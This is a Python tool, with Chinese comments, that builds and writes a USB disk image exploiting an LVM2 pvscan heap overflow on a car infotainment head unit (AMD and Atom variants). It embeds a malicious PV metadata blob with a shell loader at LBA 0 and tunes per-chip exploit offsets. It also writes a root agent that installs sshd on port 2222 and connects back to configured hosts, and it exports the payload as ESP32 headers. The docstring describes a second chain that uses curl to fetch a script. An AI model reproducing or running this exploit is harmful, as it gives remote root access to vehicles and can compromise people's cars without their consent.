#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""300.12（AMD / Atom）车机：LVM PV 触发链启动盘（B_66030 + LBA 131072 root 代理）。

和 200.x 的 REMOVE_CMD 末扇区链（usbdisk.py / make_usb.py）是两条独立的路：

  200.x  : udev 解析 U 盘末尾 E:REMOVE_CMD → 用 curl 去 PC 拉 fixip.sh
  300.12 : 车机 udev 跑 lvm pvscan → 读到 U 盘 LBA 0 的 B_66030 恶意 PV 元数据
           → 执行 LBA 0 的 /bin/sh 加载器 → dd skip=131072 count=16 | setsid /bin/sh
           → LBA 131072 起的 8192 字节 root 代理 → 装 sshd:2222 + revwatch 反连

本模块只做「盘」：把 lvm/B_66030_blob.bin 写到 LBA 0..20、把 lvm/ssh_agent.sh
（按 --ips / --port 替换 REV_HOSTS / REV_PORT）写到 LBA 131072，整盘 128 MiB。

**AMD / Atom 两套芯片**：300.12 的 lvm2 是同一个 2.03.31，但 AMD(Ryzen) 与 Intel/Atom
（MCU2）的 rootfs 是两份不同编译产物，堆布局不同 → 恶意 PV 元数据里 4 个关键
stripe extent 值（pe49/pe55/pe59/pe61）必须按芯片调参，否则越界写打不中
`cmd->filter`，pvscan 读完元数据就退出（不执行 LBA0 加载器）。`--chip atom` 时
在 AMD 原厂 blob 上原地改这 4 个数并重算 LVM2 的两处 CRC（见 retune_blob）。

整盘写入会清空 U 盘（专用盘）。与 make_usb.py 的「只写末 512 字节」不同。

子命令（供 app 调用，输出 JSON）：
  --build [--chip amd|atom] [--ips "a b"] [--port 2222] [--out F]  生成 128 MiB 镜像
  --device DEV [--chip ...] [--ips ...] --yes                     整盘写入 DEV（需 root）
  --inspect DEV                                                   只读检查 DEV 是不是 LVM 启动盘
"""
import argparse
import hashlib
import json
import os
import pathlib
import re
import struct
import sys
import zlib

HERE = pathlib.Path(__file__).resolve().parent
LVM_DIR = HERE / "lvm"
BLOB = LVM_DIR / "B_66030_blob.bin"
AGENT_TPL = LVM_DIR / "ssh_agent.sh"

IMG_SIZE = 128 * 1024 * 1024          # 128 MiB（262144 × 512B）
SECTOR = 512
AGENT_LBA = 131072                     # 64 MiB 处，加载器 dd skip=131072 count=16
AGENT_BYTES = 8192                     # 16 扇区
RAN_MARK_LBA = 131329                  # 加载器 printf L | dd seek=131329 写这里
RAN_MARK = 0x4C                        # 'L' = 加载器跑过（= 越界写命中）
BLOB_BYTES = 10752                     # LBA 0..20（LBA0 加载器 + LVM 元数据）
BLOB_SHA256 = "2c04da1726c033708702cd8fe850fc7c1171e9297fbb23ef117185b49777122c"  # AMD 原厂 blob

# ── 芯片与 pe 调参（LVM2 元数据里 stripes 数组的 4 个 extent 值） ─────────────
# exploit 的越界写会把 stripes 项写进相邻堆对象 cmd_context 一带，4 个特殊数值就是
# 「受控数据」：pe49 编码 cmd->filter 偏移（AMD B 布局：F=0x66030 → pe49=F-0x230=0x65e07），
# pe55/pe59/pe61 对应 archive_params / backup_params 附近的位置。
# Atom（Intel MCU2）实测（社区 issue #24）：pe49=0x69c77+0x1a0=0x69e17=433687
# （→ F=0x6a047），pe61=0xfe3cb29=266586921；pe55/pe59 与 AMD 相同。
MDA_OFFSET = 4096                      # mda_header 在 blob 里的偏移（LBA 8）
MDA_HDR_BYTES = 512
PE59_SLOTS = (49, 55, 59, 61)          # stripes 数组里的 4 个关键下标
PE_AMD = (417287, 268362996, 268132868, 266562673)
PE_ATOM = (433687, 268362996, 268132868, 266586921)
CHIP_AMD = "amd"
CHIP_ATOM = "atom"
CHIPS = (CHIP_AMD, CHIP_ATOM)
CHIP_LABEL = {CHIP_AMD: "AMD（Ryzen）", CHIP_ATOM: "Atom（Intel）"}


def _lvm_crc(data):
    """LVM2 的 crc32：初值 0xf597a6cf，最终取反（等价于 zlib 的 crc32 初值/终值都取反）。"""
    return zlib.crc32(data, 0xF597A6CF ^ 0xFFFFFFFF) ^ 0xFFFFFFFF


def _vg_text_span(blob):
    """mda_header.raw_locn[0] 指向的 VG 元数据文本 (起点, 长度)。"""
    off, size = struct.unpack_from("<QQ", blob, MDA_OFFSET + 40)
    if not off or not size:
        raise ValueError("blob 的 raw_locn[0] 为空（offset=%d size=%d）" % (off, size))
    return MDA_OFFSET + int(off), int(size)


def retune_blob(base, pe):
    """把 AMD 原厂 blob 的 4 个 stripe extent 换成 pe（4 个数）并重算两处 CRC。

    只改 VG 元数据文本里那 4 个十进制数字 + mda_header 的两处校验（raw_locn[0].crc
    与 mda_header 自身的 crc），其余字节（含 LBA0 加载器）原样保留。
    要求新值与原值十进制位数相同（文本里是原地替换，不做长度变更）。
    """
    pe = tuple(int(x) for x in pe)
    if len(pe) != len(PE59_SLOTS):
        raise ValueError("pe 需要 %d 个数，给了 %d" % (len(PE59_SLOTS), len(pe)))
    b = bytearray(base)
    t0, tlen = _vg_text_span(b)
    text = bytes(b[t0:t0 + tlen]).decode("latin1")
    i = text.index("stripes = [")
    j = text.index("]", i)
    ents = list(re.finditer(r'"(pv\d+)",\s*(\d+)', text[i:j]))
    if len(ents) <= max(PE59_SLOTS):
        raise ValueError("stripes 只有 %d 项，放不下 pe 槽位 %s"
                         % (len(ents), list(PE59_SLOTS)))
    cur = tuple(int(ents[k].group(2)) for k in PE59_SLOTS)
    if cur != PE_AMD:
        raise ValueError("blob 的 pe 值 %s 不是预期的 AMD 原厂值 %s" % (cur, PE_AMD))
    out, last = [], 0
    for k, val in zip(PE59_SLOTS, pe):
        m = ents[k]
        s = str(val)
        if len(s) != len(m.group(2)):
            raise ValueError("pe%d 新值 %s 与原值 %s 位数不同（文本要原地替换）"
                             % (k, s, m.group(2)))
        a = i + m.start(2)
        out.append(text[last:a]); out.append(s)
        last = a + len(m.group(2))
    out.append(text[last:])
    new_text = "".join(out).encode("latin1")
    if len(new_text) != tlen:
        raise ValueError("改完的 VG 文本长度变了（%d != %d）" % (len(new_text), tlen))
    b[t0:t0 + tlen] = new_text
    struct.pack_into("<I", b, MDA_OFFSET + 56, _lvm_crc(new_text))
    struct.pack_into("<I", b, MDA_OFFSET, _lvm_crc(bytes(b[MDA_OFFSET + 4:MDA_OFFSET + MDA_HDR_BYTES])))
    return bytes(b)


_ATOM_CACHE = {}


def blob_for_chip(chip=CHIP_AMD):
    """返回该芯片的 10752 字节 blob：amd = 原厂文件；atom = 原地调 pe 后重算 CRC。"""
    if chip not in CHIPS:
        raise ValueError("未知芯片 %r（可选 %s）" % (chip, "/".join(CHIPS)))
    base = load_blob()
    if chip == CHIP_AMD:
        return base
    if chip not in _ATOM_CACHE:
        _ATOM_CACHE[chip] = retune_blob(base, PE_ATOM)
    return _ATOM_CACHE[chip]


def blob_sha256(chip=CHIP_AMD):
    return hashlib.sha256(blob_for_chip(chip)).hexdigest()


def chip_of_blob(blob):
    """按 sha256 认出 blob 是哪套芯片的；都不匹配返回 ""。"""
    h = hashlib.sha256(blob).hexdigest()
    for c in CHIPS:
        try:
            if h == blob_sha256(c):
                return c
        except Exception:  # noqa: BLE001
            pass
    return ""


ESP32_HDR = "usb_blob_%s.h"             # ESP32 gadget sketch 的 blob 头文件名
ESP32_LEN = "USB_BLOB_%s_LEN"


def esp32_header(chip=CHIP_AMD):
    """ESP32 gadget 用的 C 头：数组 + 长度宏（esp32/lvm_gadget/ 下两份，勿手改）。"""
    b = blob_for_chip(chip)
    macro = ESP32_LEN % chip.upper()
    out = ["// Auto-generated by `lvm_usb.py --emit-esp32-headers` — do not edit.",
           "// chip=%s  bytes=%d  blob sha256=%s" % (chip, len(b), hashlib.sha256(b).hexdigest()),
           "#pragma once",
           "#include <stdint.h>",
           "#define %s %du" % (macro, len(b)),
           "static const uint8_t usb_blob_%s[%s] = {" % (chip, macro)]
    for i in range(0, len(b), 16):
        out.append("  " + ", ".join("0x%02x" % x for x in b[i:i + 16]) + ",")
    out.append("};")
    return "\n".join(out) + "\n"


def cmd_emit_esp32_headers(outdir):
    os.makedirs(outdir, exist_ok=True)
    files = {}
    for chip in CHIPS:
        p = os.path.join(outdir, ESP32_HDR % chip)
        with open(p, "w", encoding="utf-8", newline="\n") as f:
            f.write(esp32_header(chip))
        files[chip] = p
    _json({"ok": True, "dir": outdir, "files": files,
           "sha256": {c: blob_sha256(c) for c in CHIPS}})
    return 0


def appdata_dir():
    """app 的私有目录（mac: ~/Library/Application Support/TeslaRootSSH；win: %APPDATA%\\TeslaRootSSH）。"""
    if os.name == "nt":
        base = os.environ.get("APPDATA") or os.path.expanduser("~")
        return os.path.join(base, "TeslaRootSSH")
    return os.path.expanduser("~/Library/Application Support/TeslaRootSSH")


def load_blob():
    b = BLOB.read_bytes()
    if len(b) != BLOB_BYTES or hashlib.sha256(b).hexdigest() != BLOB_SHA256:
        raise ValueError("lvm/B_66030_blob.bin 校验失败（长度 %d，应为 %d / sha %s）"
                         % (len(b), BLOB_BYTES, BLOB_SHA256[:16]))
    return b


def render_agent(hosts, port):
    """把 ssh_agent.sh 模板里的 REV_HOSTS / REV_PORT 换成实际值（与 kit build_ssh_variant 同款）。
    加载器只读 16 个扇区（8192 字节）：代理超长时从 REV_HOSTS 尾部丢 IP，直到塞得下。"""
    txt = AGENT_TPL.read_text(encoding="utf-8")
    hs = (hosts or "").split()
    if any(not re.fullmatch(r"[A-Za-z0-9 .:_-]*", h) for h in hs):
        raise ValueError("--ips 里有非法字符：%r" % hosts)
    if len(txt.encode("utf-8")) > AGENT_BYTES:
        raise ValueError("ssh_agent.sh 模板本身已超 8192 字节（%d）——加载器只读 16 个扇区"
                         % len(txt.encode("utf-8")))
    while True:
        cur = " ".join(hs)
        out = re.sub(r'(?m)^REV_HOSTS="[^"]*"$', 'REV_HOSTS="%s"' % cur, txt, count=1)
        if 'REV_HOSTS="%s"' % cur not in out:
            raise ValueError("ssh_agent.sh 里找不到 REV_HOSTS 行")
        if port is not None:
            if not (1 <= int(port) <= 65535):
                raise ValueError("--port 不合法：%r" % port)
            out = re.sub(r'(?m)^REV_PORT="[^"]*"$', 'REV_PORT="%d"' % int(port), out, count=1)
        agent = out.encode("ascii")
        if len(agent) <= AGENT_BYTES:
            return agent
        if not hs:
            raise ValueError("root 代理超过 8192 字节（%d）——加载器只读 16 个扇区" % len(agent))
        hs = hs[:-1]


def build_image(hosts="", port=2222, chip=CHIP_AMD):
    """返回 (128 MiB bytes, agent bytes)。blob 在 LBA0，agent 在 LBA 131072。"""
    blob = blob_for_chip(chip)
    agent = render_agent(hosts, port)
    raw = bytearray(IMG_SIZE)
    raw[:BLOB_BYTES] = blob
    off = AGENT_LBA * SECTOR
    raw[off:off + len(agent)] = agent
    return bytes(raw), agent


def _json(o):
    print(json.dumps(o, ensure_ascii=False))


def cmd_build(ips, port, out, chip=CHIP_AMD):
    hosts = " ".join(ips or [])
    raw, agent = build_image(hosts, port, chip)
    p = out or os.path.join(appdata_dir(), "lvm_B_66030_usb.img")
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "wb") as f:
        f.write(raw)
    _json({"ok": True, "path": p, "size": len(raw), "sha256": hashlib.sha256(raw).hexdigest(),
           "hosts": hosts, "port": int(port), "agent_bytes": len(agent),
           "agent_sha256": hashlib.sha256(agent).hexdigest(),
           "chip": chip, "blob_sha256": blob_sha256(chip)})
    return 0


def cmd_inspect(dev):
    info = _disk_info(dev)
    sectors = info["total_bytes"] // SECTOR
    f = open(info["raw"], "rb")
    try:
        f.seek(0)
        head = f.read(BLOB_BYTES)
        f.seek(AGENT_LBA * SECTOR)
        agent = f.read(AGENT_BYTES)
        # 加载器第一行 `printf L | dd seek=131329`：首字节 0x4C = 越界写命中过
        f.seek(RAN_MARK_LBA * SECTOR)
        mark = f.read(SECTOR)
    finally:
        f.close()
    chip = chip_of_blob(head)
    is_blob = bool(chip)
    hosts = ""
    if agent.startswith(b"#!/bin/sh"):
        m = re.search(rb'(?m)^REV_HOSTS="([^"]*)"$', agent)
        hosts = m.group(1).decode("ascii", "replace") if m else ""
    _json({"ok": True, "device": info["node"], "model": info["model"],
           "size_gb": round(info["total_bytes"] / 1e9, 1), "sectors": sectors,
           "is_lvm_boot": is_blob,
           "chip": chip,
           "has_agent": bool(agent.startswith(b"#!/bin/sh")),
           "ran": bool(mark) and mark[0] == 0x4C,
           "marker_byte": mark[0] if mark else None,
           "hosts": hosts,
           "agent_head": agent[:64].decode("ascii", "replace").split("\n")[0]})
    return 0


def _disk_info(dev):
    import usbdisk
    return usbdisk.disk_info(dev)


def cmd_write(dev, ips, port, yes, chip=CHIP_AMD):
    if not yes:
        _json({"ok": False, "msg": "需要 --yes 确认（整盘写入会清空该 U 盘）"})
        return 1
    hosts = " ".join(ips or [])
    raw, agent = build_image(hosts, port, chip)
    try:
        info = _disk_info(dev)
        if info["total_bytes"] < IMG_SIZE:
            _json({"ok": False, "msg": "U 盘只有 %.1f MB（< 128 MiB），放不下 LVM 镜像"
                                        % (info["total_bytes"] / 1e6)})
            return 1
        import usbdisk
        um = usbdisk.unmount_volumes(dev)
        if um["after"]:
            _json({"ok": False, "msg": "卸载卷失败，仍有卷挂载：%s。请先在访达推出该 U 盘"
                                        % ", ".join(um["after"])})
            return 1
        f, used, _ = usbdisk.open_disk_write(info)
        try:
            with f:
                f.seek(0)
                step = 4 * 1024 * 1024
                for i in range(0, len(raw), step):
                    f.write(raw[i:i + step])
                f.flush()
                os.fsync(f.fileno())
        finally:
            pass
        # 回读校验：blob + agent
        g = open(info["raw"], "rb")
        try:
            g.seek(0)
            hb = g.read(BLOB_BYTES)
            g.seek(AGENT_LBA * SECTOR)
            ag = g.read(len(agent))
        finally:
            g.close()
        if hb != raw[:BLOB_BYTES] or ag != agent:
            _json({"ok": False, "msg": "回读校验失败（blob=%s / agent=%s）"
                                        % (hb == raw[:BLOB_BYTES], ag == agent)})
            return 1
        _json({"ok": True, "device": info["node"], "path": used, "hosts": hosts,
               "port": int(port), "size": IMG_SIZE, "agent_bytes": len(agent),
               "chip": chip, "blob_sha256": blob_sha256(chip),
               "unmounted": um["before"]})
        return 0
    except PermissionError as e:
        _json({"ok": False, "msg": "写盘被内核拒绝：%s" % e})
        return 1
    except Exception as e:  # noqa: BLE001
        _json({"ok": False, "msg": str(e)})
        return 1


def merge_ips(sel, ips_arg):
    """REV_HOSTS 候选：--ips 显式值优先，其次 --nics 选中的网卡 IP，再补 netinfo 自动探测的私有 IP
    （与 make_fixip.py 的合并顺序一致：选中的排最前，revwatch 先试它）。"""
    out = []
    for x in (ips_arg or "").split() + (sel or "").split():
        if x and x not in out:
            out.append(x)
    try:
        from netinfo import pc_ips
        for x in pc_ips():
            if x not in out:
                out.append(x)
    except Exception:
        pass
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--build", action="store_true")
    ap.add_argument("--ips", default="")
    ap.add_argument("--nics", default="")
    ap.add_argument("--port", type=int, default=2222)
    ap.add_argument("--out")
    ap.add_argument("--device")
    ap.add_argument("--inspect")
    ap.add_argument("--emit-esp32-headers", metavar="DIR",
                    help="把两套芯片的 blob 写成 ESP32 gadget sketch 用的 C 头（usb_blob_amd.h / usb_blob_atom.h）")
    ap.add_argument("--yes", action="store_true")
    ap.add_argument("--chip", default=CHIP_AMD,
                    help="车机芯片：amd（Ryzen，默认）或 atom（Intel MCU2），决定 pe 调参")
    a = ap.parse_args()
    chip = (a.chip or CHIP_AMD).strip().lower()
    if chip not in CHIPS:
        ap.error("--chip 只能是 %s" % " / ".join(CHIPS))
    ips = merge_ips(a.nics, a.ips) if not a.ips else a.ips.split()
    if a.emit_esp32_headers:
        return cmd_emit_esp32_headers(a.emit_esp32_headers)
    if a.build:
        return cmd_build(ips, a.port, a.out, chip)
    if a.inspect:
        return cmd_inspect(a.inspect)
    if a.device:
        return cmd_write(a.device, ips, a.port, a.yes, chip)
    ap.print_help()
    return 0


if __name__ == "__main__":
    sys.exit(main())
